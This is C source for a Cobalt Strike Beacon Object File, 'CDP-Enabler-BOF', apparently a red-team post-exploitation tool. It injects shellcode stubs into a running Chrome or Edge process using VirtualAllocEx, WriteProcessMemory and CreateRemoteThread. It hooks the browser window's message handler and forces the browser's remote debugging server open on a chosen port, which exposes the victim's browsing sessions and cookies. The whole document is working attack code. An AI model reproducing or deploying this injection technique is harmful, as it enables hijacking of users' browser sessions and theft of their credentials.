    SIZE_T text_size = 0, rdata_size = 0;
    uintptr_t entry1 = 0;
    uint64_t destr_addrs[32];
    int destr_count = 0;
    int start_hits = 0;
    int new_hits = 0;

    if (!GetRemoteSectionInfo(hProcess, (uint8_t*)module_base, &text_base, &text_size, &rdata_base, &rdata_size)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to read remote PE sections");
        return FALSE;
    }

    start_hits = CountRemoteSignatureHits(
        hProcess, text_base, text_size, target->start_sig, target->start_mask, target->start_sig_len, start_server);
    if (start_hits == 0 && target->browser_name[0] == 'e') {
        start_hits = CountRemoteSignatureHits(
            hProcess, text_base, text_size, EDGE_159_START_SIG, EDGE_START_MASK,
            sizeof(EDGE_159_START_SIG), start_server);
        if (start_hits == 1)
            BeaconPrintf(CALLBACK_OUTPUT, "[*] matched Edge 159 start routine");
    }
    if (start_hits == 0 || !*start_server) {
        BeaconPrintf(CALLBACK_ERROR, "[-] StartRemoteDebuggingServer signature not found");
        return FALSE;
    }
    if (start_hits != 1) {
        BeaconPrintf(CALLBACK_ERROR, "[-] StartRemoteDebuggingServer signature was not unique (hits=%d)", start_hits);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[*] resolved start routine = 0x%p", (void*)*start_server);

    *chrome_new = (uintptr_t)ResolveCallAfterMovEcxImmediate(
        hProcess, *start_server, 0x90, text_base, text_size);
    if (!*chrome_new && target->browser_name[0] == 'e') {
        *chrome_new = (uintptr_t)ResolveCallAfterMovEcxImmediate(
            hProcess, *start_server, 0xA8, text_base, text_size);
    }
    if (!*chrome_new) {
        if (target->browser_name[0] == 'e') {
            new_hits = CountRemoteSignatureHits(
                hProcess, text_base, text_size,
                EDGE_154_OPERATOR_NEW_SIG, EDGE_154_OPERATOR_NEW_MASK,
                sizeof(EDGE_154_OPERATOR_NEW_SIG), chrome_new);
        } else {
            new_hits = CountRemoteSignatureHits(
                hProcess, text_base, text_size,
                CHROME_154_OPERATOR_NEW_SIG, CHROME_154_OPERATOR_NEW_MASK,
                sizeof(CHROME_154_OPERATOR_NEW_SIG), chrome_new);
        }
        if (new_hits != 1) *chrome_new = 0;
    }
    if (!*chrome_new) {
        *chrome_new = (uintptr_t)ResolveUniqueRemoteSignature(
            hProcess, text_base, text_size,
            OPERATOR_NEW_SIG_V147, OPERATOR_NEW_MASK_V147, sizeof(OPERATOR_NEW_SIG_V147),
            OPERATOR_NEW_SIG_V158, OPERATOR_NEW_MASK_V158, sizeof(OPERATOR_NEW_SIG_V158));
    }
    if (!*chrome_new) {
        BeaconPrintf(CALLBACK_ERROR, "[-] operator new signature not found");
        return FALSE;
    }

    entry1 = (uintptr_t)ResolveUniqueRemoteSignature(
        hProcess, text_base, text_size,
        target->entry1_sig, target->entry1_mask, target->entry1_sig_len,
        target->entry1_alt_sig, target->entry1_alt_mask, target->entry1_alt_sig_len);
    if (!entry1) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CreateForHttpServer signature not found");
        return FALSE;
    }

    destr_count = ScanRemoteForAllSignatures(
        hProcess, text_base, text_size,
        VTABLE_ENTRY0_SIG_V147, VTABLE_ENTRY0_MASK_V147, sizeof(VTABLE_ENTRY0_SIG_V147),
        destr_addrs, 32);
    if (destr_count < 32) {
        destr_count += ScanRemoteForAllSignatures(
            hProcess, text_base, text_size,
            VTABLE_ENTRY0_SIG_V158, VTABLE_ENTRY0_MASK_V158, sizeof(VTABLE_ENTRY0_SIG_V158),
            destr_addrs + destr_count, 32 - destr_count);
    }

    *factory_vtable = (uintptr_t)FindVtableInRdata(
        hProcess, rdata_base, rdata_size, destr_addrs, destr_count, (uint64_t)entry1,
        text_base, text_size);
    if (!*factory_vtable) {
        BeaconPrintf(CALLBACK_ERROR, "[-] TCPServerSocketFactory vtable was absent or ambiguous");
        return FALSE;
    }

    return TRUE;
}

void go(char* args, int len) {
    TARGET_CFG targets[] = {
        { "edge", L"msedge.exe", L"msedge.dll",
          EDGE_START_SIG, EDGE_START_MASK, sizeof(EDGE_START_SIG),
          EDGE_ENTRY1_SIG, NULL, sizeof(EDGE_ENTRY1_SIG),
          NULL, NULL, 0 },
        { "chrome", L"chrome.exe", L"chrome.dll",
          CHROME_START_SIG, CHROME_START_MASK, sizeof(CHROME_START_SIG),
          CHROME_ENTRY1_SIG, CHROME_ENTRY1_MASK, sizeof(CHROME_ENTRY1_SIG),
          EDGE_ENTRY1_SIG, NULL, sizeof(EDGE_ENTRY1_SIG) }
    };
    datap parser;
    TARGET_CFG* target = NULL;
    DWORD pid = 0;
    HWND hwnd;
    uintptr_t browser_base = 0;
    DWORD browser_size = 0;
    HANDLE hProcess = NULL;
    LPVOID remote_mem = NULL;
    SIZE_T total_size = 0x1000;
    unsigned char* local_page = NULL;
    SIZE_T written = 0;
    HANDLE hThread = NULL;
    INSTALL_CTX install_ctx;
    WNDPROC_CTX wnd_ctx;
    uintptr_t set_window_long_ptr_a = 0;
    uintptr_t install_stub_remote, wnd_stub_remote, install_ctx_remote, wnd_ctx_remote;
    uintptr_t start_server = 0, chrome_new = 0, factory_vtable = 0;
    DWORD exit_code = 0;
    int port = 0;
    int ti;
    char* browser_arg = NULL;
    int browser_len = 0;

    if (!bofstart()) {
        static const char message[] = "[-] Failed to initialize the output buffer\n";
        BeaconOutput(CALLBACK_ERROR, (char*)message, sizeof(message) - 1);
        BOF_RETURN();
    }

    BeaconPrintf(CALLBACK_OUTPUT, "=== CDP-Enabler-BOF ===");

    if (len <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Missing required arguments. Expected: <chrome|edge> <port>");
        BOF_RETURN();
    }

    BeaconDataParse(&parser, args, len);
    browser_arg = BeaconDataExtract(&parser, &browser_len);
    if (!browser_arg || browser_len <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Missing required browser argument. Expected: <chrome|edge>");
        BOF_RETURN();
    }

    if (BeaconDataLength(&parser) < 4) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Missing required port argument.");
        BOF_RETURN();
    }
    port = BeaconDataInt(&parser);
    if (port <= 8999 || port > 65535) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Invalid port: %d", port);
        BOF_RETURN();
    }

    for (ti = 0; ti < (int)(sizeof(targets)/sizeof(targets[0])); ti++) {
        if (ascii_equals_literal(browser_arg, browser_len, targets[ti].browser_name)) {
            target = &targets[ti];
            break;
        }
    }
    if (!target) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Invalid browser argument. Expected 'chrome' or 'edge'.");
        BOF_RETURN();
    }

    pid = FindBrowserProcess(target->process_name);
    if (!pid) {
        BeaconPrintf(CALLBACK_ERROR, "[-] %ls browser process was not found", target->process_name);
        BOF_RETURN();
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] Target = %ls, PID %lu", target->process_name, (unsigned long)pid);

    hwnd = FindBrowserWindowForPid(pid);
    if (!hwnd) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Could not find top-level browser window");
        BOF_RETURN();
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] Browser window 0x%p", hwnd);

    if (!GetRemoteModule(pid, target->module_name_w, &browser_base, &browser_size)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Could not locate target DLL in browser");
        BOF_RETURN();
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] %ls base = 0x%p", target->module_name_w, (void*)browser_base);

    if (!GetRemoteSystemProc(pid, L"user32.dll", "SetWindowLongPtrA", &set_window_long_ptr_a)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Could not resolve remote SetWindowLongPtrA");
        BOF_RETURN();
    }

    hProcess = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
                           PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
                           FALSE, pid);
    if (!hProcess) {
        BeaconPrintf(CALLBACK_ERROR, "[-] OpenProcess failed: %lu", (unsigned long)GetLastError());
        BOF_RETURN();
    }

    if (!ResolveSymbolsRuntime(hProcess, browser_base, target, &start_server, &chrome_new, &factory_vtable)) {
        CloseHandle(hProcess);
        BOF_RETURN();
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] StartRemoteDebuggingServer = 0x%p", (void*)start_server);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] operator new = 0x%p", (void*)chrome_new);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] factory vtable = 0x%p", (void*)factory_vtable);

    remote_mem = VirtualAllocEx(hProcess, NULL, total_size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remote_mem) {
        BeaconPrintf(CALLBACK_ERROR, "[-] VirtualAllocEx failed: %lu", (unsigned long)GetLastError());
        CloseHandle(hProcess);
        BOF_RETURN();
    }

    local_page = (unsigned char*)HeapAlloc(GetProcessHeap(), 0, total_size);
    if (!local_page) {
        BeaconPrintf(CALLBACK_ERROR, "[-] HeapAlloc failed");
        VirtualFreeEx(hProcess, remote_mem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        BOF_RETURN();
    }

    bof_memset(&install_ctx, 0, sizeof(install_ctx));
    bof_memset(&wnd_ctx, 0, sizeof(wnd_ctx));
    bof_memset(local_page, 0, total_size);

    install_ctx_remote = (uintptr_t)remote_mem + 0x000;
    wnd_ctx_remote     = (uintptr_t)remote_mem + 0x040;
    install_stub_remote= (uintptr_t)remote_mem + 0x100;
    wnd_stub_remote    = (uintptr_t)remote_mem + 0x180;

    install_ctx.hwnd = (UINT64)(uintptr_t)hwnd;
    install_ctx.new_wndproc = (UINT64)wnd_stub_remote;
    install_ctx.set_window_long_ptr_a = (UINT64)set_window_long_ptr_a;

    wnd_ctx.old_wndproc = 0;
    wnd_ctx.set_window_long_ptr_a = (UINT64)set_window_long_ptr_a;
    wnd_ctx.start_remote_debugging_server = (UINT64)start_server;
    wnd_ctx.chrome_new = (UINT64)chrome_new;
    wnd_ctx.factory_vtable = (UINT64)factory_vtable;
    wnd_ctx.port = (UINT32)port;
    wnd_ctx.mode = 0;

    memcpy(local_page + 0x000, &install_ctx, sizeof(install_ctx));
    memcpy(local_page + 0x040, &wnd_ctx, sizeof(wnd_ctx));
    memcpy(local_page + 0x100, INSTALL_STUB, sizeof(INSTALL_STUB));
    memcpy(local_page + 0x180, WNDPROC_STUB_TEMPLATE, sizeof(WNDPROC_STUB_TEMPLATE));
    PatchQword(local_page + 0x180, 7, (UINT64)wnd_ctx_remote);

    if (!WriteProcessMemory(hProcess, remote_mem, local_page, total_size, &written) || written != total_size) {
        BeaconPrintf(CALLBACK_ERROR, "[-] WriteProcessMemory failed: %lu", (unsigned long)GetLastError());
        HeapFree(GetProcessHeap(), 0, local_page);
        VirtualFreeEx(hProcess, remote_mem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        BOF_RETURN();
    }

    hThread = CreateRemoteThread(hProcess, NULL, 0,
        (LPTHREAD_START_ROUTINE)install_stub_remote,
        (LPVOID)install_ctx_remote, 0, NULL);
    if (!hThread) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CreateRemoteThread(install) failed: %lu", (unsigned long)GetLastError());
        HeapFree(GetProcessHeap(), 0, local_page);
        VirtualFreeEx(hProcess, remote_mem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        BOF_RETURN();
    }
    WaitForSingleObject(hThread, 5000);
    GetExitCodeThread(hThread, &exit_code);
    CloseHandle(hThread);
    hThread = NULL;
    BeaconPrintf(CALLBACK_OUTPUT, "[+] Install stub exit code: %lu", (unsigned long)exit_code);

    if (!ReadProcessMemory(hProcess, (LPCVOID)install_ctx_remote, &install_ctx, sizeof(install_ctx), &written) ||
        written != sizeof(install_ctx)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] ReadProcessMemory(install_ctx) failed: %lu", (unsigned long)GetLastError());
        HeapFree(GetProcessHeap(), 0, local_page);
        VirtualFreeEx(hProcess, remote_mem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        BOF_RETURN();
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] Original WndProc = 0x%p", (void*)(uintptr_t)install_ctx.old_wndproc);

    wnd_ctx.old_wndproc = install_ctx.old_wndproc;
    if (!WriteProcessMemory(hProcess, (LPVOID)wnd_ctx_remote, &wnd_ctx, sizeof(wnd_ctx), &written) ||
        written != sizeof(wnd_ctx)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] WriteProcessMemory(wnd_ctx) failed: %lu", (unsigned long)GetLastError());
        HeapFree(GetProcessHeap(), 0, local_page);
        VirtualFreeEx(hProcess, remote_mem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[*] Sending trigger message 0x%X", WM_START_CDP_REMOTE);
    SendMessageA(hwnd, WM_START_CDP_REMOTE, 0, 0);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] Trigger sent. Validate with netstat or curl http://localhost:%d/json/version", port);

    HeapFree(GetProcessHeap(), 0, local_page);
    VirtualFreeEx(hProcess, remote_mem, 0, MEM_RELEASE);
    CloseHandle(hProcess);
    printoutput(TRUE);
}
